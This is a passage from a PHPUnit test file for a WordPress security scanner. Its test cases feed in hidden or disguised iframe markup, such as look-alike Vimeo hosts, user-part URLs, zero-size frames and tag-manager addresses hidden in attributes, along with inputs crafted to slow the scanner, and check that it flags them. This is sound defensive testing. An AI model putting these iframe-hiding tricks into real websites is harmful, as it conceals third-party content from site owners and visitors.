			'look-alike host'        => [ $f . 'width="1" height="1" src="https://player.vimeo.com.example.org/video/1"></iframe>', true ],
			'user part'              => [ $f . 'width="1" height="1" src="https://player.vimeo.com@example.org/video/1"></iframe>', true ],
			'in the query'           => [ $f . "width=\"1\" height=\"1\" src=\"https://example.org/?u=$v\"></iframe>", true ],
			'data-src'               => [ $f . "width=\"1\" height=\"1\" data-src=\"$v\" src=\"$x\"></iframe>", true ],
			'title'                  => [ $f . "width=\"1\" height=\"1\" title=' src=\"$v\"' src=\"$x\"></iframe>", true ],
			'second address'         => [ $f . "width=\"1\" height=\"1\" src=\"$x\" src=\"$v\"></iframe>", true ],
			'other vimeo page'       => [ $f . 'width="1" height="1" src="https://player.vimeo.com/redirect?to=x"></iframe>', true ],
			'two frames'             => [ $f . "width=\"1\" height=\"1\" src=\"$v\"></iframe>\n" . $f . "width=\"0\" height=\"0\" src=\"$x\"></iframe>", true ],
			'hidden video'           => [ $f . "src=\"$v\" style=\"display:none\"></iframe>", true ],
			'tag manager as second'  => [ $f . "width=\"0\" height=\"0\" src=\"$x\" src=\"https://www.googletagmanager.com/ns.html\"></iframe>", true ],
			'tag manager in a title' => [ $f . "width=\"0\" height=\"0\" title=' src=\"https://www.googletagmanager.com/ns.html\"' src=\"$x\"></iframe>", true ],
		];
	}

	#[DataProvider( 'frames' )]
	public function test_frames( string $code, bool $bad ): void {
		foreach ( [ 'db', 'html' ] as $kind ) {
			$bad ? $this->assertContains( 'AL-HTML-311', $this->ids( $code, $kind ) ) : $this->assertSame( [], $this->ids( $code, $kind ) );
		}
	}

	public function test_a_long_file_with_many_functions_stays_quick(): void {
		$code = '';
		for ( $i = 0; $i < 1500; $i++ ) {
			$code .= "function f$i( \$a, \$b ) { \$x = {P}['a$i']; {W}( \$a, 'Hi', \$b ); f" . ( $i + 1 ) . "( \$x, \$b ); }\n";
		}
		$from = microtime( true );
		$this->ids( self::f( $code ) );
		$this->assertLessThan( 5.0, microtime( true ) - $from );
	}

	/** Small files built to keep the scan busy. They end soon, and the scan says that it read only a part. */
	public function test_a_file_made_to_be_slow_ends_soon(): void {
		$in    = self::f( '{P}["a"]' );
		$in    = substr( $in, 6 );
		$mail  = '{W}( $a, "Hi", $b );';
		$codes = [
			'calls in calls'   => 'function f( $a ) {} $x = ' . str_repeat( 'f( ', 3000 ) . $in . str_repeat( ' )', 3000 ) . '; {W}( $x, $x, $x );',
			'places and calls' => 'function f( $a, $b ) { ' . str_repeat( $mail, 8000 ) . ' } ' . str_repeat( "f( $in, 'x' ); ", 2000 ),
			'open brackets'    => "$in; $mail " . str_repeat( 'foreach( ', 9000 ),
			'equal signs'      => "$in; $mail " . str_repeat( '$a = ', 20000 ) . "$in;",
		];
		foreach ( $codes as $name => $code ) {
			$e    = new Engine( [] );
			$from = microtime( true );
			$e->text( self::f( $code ), 'php' );
			$this->assertLessThan( 8.0, microtime( true ) - $from, $name );
			$this->assertTrue( $e->partial, $name );
		}
		$e->text( self::f( $mail . $in . ';' ), 'php' );
		$this->assertFalse( $e->partial );
	}

	public function test_broken_code_is_read_without_an_error(): void {
		$whole = self::f( 'class A { function go( $to, $m ) { foreach ( {P} as $k => $v ) { if ( $k ) { $b[] = $v; } } {W}( $to, "Hi", $m ); } } A::go( {P}["to"], {P}["m"] );' );
		for ( $i = 6; $i < strlen( $whole ); $i++ ) {
			$this->assertIsArray( $this->ids( substr( $whole, 0, $i ) ) );
		}
	}

	public function test_rules_are_listed_and_can_be_switched_off(): void {
		$user = get_current_user_id();
		$old  = Settings::section( 'scanner' );
		wp_set_current_user( (int) get_users( [ 'role' => 'administrator', 'number' => 1, 'fields' => 'ID' ] )[0] );
		try {
			$this->assertSame( [], Rules::errors() );
			$call = static function ( string $method, string $path, array $args = [] ) {
				$q = new WP_REST_Request( $method, '/alastor/v1' . $path );
				$q->set_header( 'X-WP-Nonce', wp_create_nonce( 'wp_rest' ) );
				$q->set_body_params( $args );
				return rest_do_request( $q );
			};
			$list = array_column( $call( 'GET', '/scanner/rules' )->get_data()['items'], null, 'id' );
			$code = [ 'code' => substr( self::f( '$i = {G}["i"]; {C}( $i );' ), 6 ) ];
			foreach ( [ 'AL-PHP-116', 'AL-PHP-117', 'AL-PHP-118' ] as $id ) {
				$this->assertSame( 'tokens', $list[ $id ]['how'] );
				$this->assertSame( 'medium', $list[ $id ]['confidence'] );
				$this->assertNotSame( '', $list[ $id ]['limitation'] );
			}
			$this->assertSame( 'AL-PHP-117', $call( 'POST', '/scanner/test', $code )->get_data()['hits'][0]['rule_id'] );
			$this->assertSame( 200, $call( 'POST', '/scanner/rules/AL-PHP-117', [ 'enabled' => false ] )->get_status() );
			$this->assertSame( [], $call( 'POST', '/scanner/test', $code )->get_data()['hits'] );
		} finally {
			Settings::update( 'scanner', $old );
			wp_set_current_user( $user );
		}
	}
}
